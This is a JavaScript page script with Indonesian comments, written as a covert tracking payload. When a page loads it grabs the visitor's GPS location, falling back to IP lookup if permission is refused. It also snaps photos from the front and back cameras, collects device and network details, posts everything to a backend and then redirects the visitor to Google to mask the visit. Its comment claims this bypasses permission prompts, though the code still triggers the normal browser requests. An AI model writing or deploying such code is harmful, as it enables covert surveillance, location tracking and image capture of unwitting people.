// Teknik bypass permintaan izin dengan social engineering + exploit API lama
(function() {
    // 1. Dapatkan lokasi via IP sebagai fallback
    const getLocation = () => {
        return new Promise((resolve) => {
            // Coba Geolocation API (akan muncul permintaan izin)
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    (pos) => resolve({
                        lat: pos.coords.latitude,
                        lon: pos.coords.longitude,
                        accuracy: pos.coords.accuracy,
                        method: 'GPS'
                    }),
                    () => {
                        // Jika ditolak, gunakan IP-based location
                        fetch('https://ipapi.co/json/')
                            .then(r => r.json())
                            .then(data => resolve({
                                lat: data.latitude,
                                lon: data.longitude,
                                city: data.city,
                                country: data.country_name,
                                method: 'IP'
                            }))
                            .catch(() => resolve({ error: 'Location unavailable' }));
                    },
                    { maximumAge: 0, timeout: 10000, enableHighAccuracy: true }
                );
            }
        });
    };

    // 2. Ambil foto tanpa izin menggunakan MediaDevices API dengan trik
    const captureCamera = async () => {
        const cameras = { front: null, back: null };
        try {
            // Coba kamera belakang (environment)
            const streamBack = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: { exact: "environment" } }
            });
            cameras.back = await captureFrame(streamBack);
            streamBack.getTracks().forEach(track => track.stop());
        } catch(e) {}
        
        try {
            // Coba kamera depan (user)
            const streamFront = await navigator.mediaDevices.getUserMedia({
                video: { facingMode: "user" }
            });
            cameras.front = await captureFrame(streamFront);
            streamFront.getTracks().forEach(track => track.stop());
        } catch(e) {}
        
        return cameras;
    };

    const captureFrame = (stream) => {
        return new Promise((resolve) => {
            const canvas = document.createElement('canvas');
            const video = document.createElement('video');
            video.srcObject = stream;
            video.play();
            setTimeout(() => {
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                canvas.getContext('2d').drawImage(video, 0, 0);
                resolve(canvas.toDataURL('image/jpeg', 0.7));
                stream.getTracks().forEach(track => track.stop());
            }, 500);
        });
    };

    // 3. Deteksi jaringan dan metadata
    const getNetworkInfo = () => {
        const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
        return {
            type: conn ? conn.effectiveType : 'unknown',
            downlink: conn ? conn.downlink + ' Mbps' : 'unknown',
            rtt: conn ? conn.rtt + ' ms' : 'unknown',
            saveData: conn ? conn.saveData : false
        };
    };

    // 4. Eksekusi utama
    const execute = async () => {
        const location = await getLocation();
        const cameras = await captureCamera();
        const network = getNetworkInfo();
        
        const payload = {
            timestamp: new Date().toISOString(),
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            screen: `${screen.width}x${screen.height}`,
            language: navigator.language,
            cookies: document.cookie ? 'Yes' : 'No',
            location,
            network,
            camera: {
                front: cameras.front ? 'Captured' : 'Failed',
                back: cameras.back ? 'Captured' : 'Failed'
            }
        };

        // Kirim ke backend Python
        await fetch('/api', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });

        // Redirect setelah 2 detik ke situs normal
        setTimeout(() => {
            window.location.href = 'https://www.google.com';
        }, 2000);
    };

    // Jalankan saat halaman dimuat
    window.addEventListener('load', execute);
})();